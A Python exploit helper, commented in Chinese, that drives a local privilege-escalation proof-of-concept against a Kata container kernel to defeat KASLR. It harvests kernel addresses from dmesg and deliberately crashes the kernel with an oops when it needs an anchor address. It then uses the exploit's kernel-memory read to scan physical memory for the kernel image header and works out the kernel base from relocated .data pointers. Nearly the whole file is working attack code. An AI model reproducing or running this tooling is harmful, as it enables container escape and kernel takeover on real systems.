#!/usr/bin/env python3
"""在直接映射里定位内核镜像 -> 读 .data 里的运行时指针 -> 反推 _text 基址。
不依赖 percpu、不依赖 KASLR 假设。"""
import os, re, struct, subprocess, sys, glob, shutil

POC = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc"
LPE = POC + "/bin/lpe2"
KIMG = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/target_dump/kimage.full.bin"
HDR = b"\xfc\x0f\x01\x15\xa0\x2b\x26\x03"
POB = 0xffff800000000000          # 本 boot 实测的直接映射基址

def dump(anchor, base, ln, out="/tmp/d1.bin"):
    env = dict(os.environ, ALLUPD=hex(anchor), MODE="dump", DUMP_BASE=hex(base),
               DUMP_LEN=str(ln), GAP_SKIP=str(ln), OUTFILE=out)
    for _ in range(2):
        if os.path.exists(out): os.remove(out)
        subprocess.run([LPE], cwd=POC, env=env, capture_output=True, timeout=120)
        if os.path.exists(out):
            d = open(out, "rb").read()
            if d: return d
    return b""

def ranges(anchor, addrs, ln=8):
    """一次运行读多段；返回 {addr: bytes}"""
    od = "/tmp/rs"; shutil.rmtree(od, ignore_errors=True); os.makedirs(od)
    env = dict(os.environ, ALLUPD=hex(anchor), MODE="dump",
               RANGES=",".join("%x:%d" % (a, ln) for a in addrs), OUTDIR=od)
    subprocess.run([LPE], cwd=POC, env=env, capture_output=True, timeout=180)
    out = {}
    fs = sorted(glob.glob(od + "/range*.bin"))
    for i, a in enumerate(addrs):
        p = "%s/range%02d.bin" % (od, i)
        if os.path.exists(p):
            d = open(p, "rb").read()
            if d: out[a] = d
    return out

def find_anchor(t):
    cand, seen = [], set()
    for x in re.findall(r"\bffff[0-9a-f]{10,12}\b", t):
        v = int(x, 16)
        if not (0xffff800000000000 <= v < 0xffffff0000000000): continue
        if v >= 0xffffffff00000000: continue
        v &= ~0xfff
        if v not in seen: seen.add(v); cand.append(v)
    for a in cand[:10]:
        d = dump(a, a, 8)
        if len(d) >= 8:
            print("[*] 可用锚点 %016x  (=%s)" % (a, d[:8].hex()))
            return a
    return 0

def main():
    t = subprocess.run("dmesg", shell=True, capture_output=True, text=True).stdout
    anchor = find_anchor(t)
    if not anchor:
        print("[*] 先制造一次 oops 取锚点")
        subprocess.run([LPE], cwd=POC, env=dict(os.environ, MODE="lpe", STAGE="probe"),
                       capture_output=True, timeout=60)
        anchor = find_anchor(subprocess.run("dmesg", shell=True, capture_output=True, text=True).stdout)
    if not anchor: print("[!] 无可用锚点"); return 1

    # 在 2MB 网格上找镜像头（先扫 0..1GB，命中概率最高）
    for lo, hi in ((0x0, 0x40000000), (0x40000000, 0x80000000), (0x80000000, 0x100000000)):
        addrs = [POB + p for p in range(lo, hi, 0x200000)]
        for i in range(0, len(addrs), 64):
            batch = addrs[i:i + 64]
            got = ranges(anchor, batch)
            for a, d in got.items():
                if d[:8] == HDR:
                    phys = a - POB
                    print("[+] 镜像在 phys=%#x (%s)" % (phys, a and hex(a)))
                    return image_base(anchor, a)
            if len(got) == 0:
                pass
        print("[*] 扫完 %#x-%#x" % (lo, hi))
    # 换一个镜像内偏移再扫一次（有些 boot 的 +0x1000000 未必对齐到网格）
    print("[!] 头部 2MB 网格未命中")
    return 1

def image_base(anchor, imga):
    """读镜像内 .data 的运行时指针，减去静态值得到 slide。"""
    kd = open(KIMG, "rb").read()
    # 找一段静态非零、且运行时应当被重定位过的指针：取 .data 起点附近的几个 qword
    for off in range(0x1200000, 0x1400000, 8):
        want = kd[off:off + 8]
        d = dump(anchor, imga + off, 8)
        if len(d) < 8: continue
        if d[:8] == want:      # 未被重定位（0 或静态值）
            continue
        v0 = struct.unpack("<Q", want)[0]
        v1 = struct.unpack("<Q", d[:8])[0]
        slide = v1 - v0
        base = 0xffffffff81000000 + slide
        if base & 0x1fffff: continue
        h = dump(anchor, base, 32)
        if h[:len(HDR)] == HDR:
            print("[+] BASE=%016x (slide=%#x)" % (base, slide))
            return 0
    print("[!] 未能从 .data 反推"); return 1

sys.exit(main())
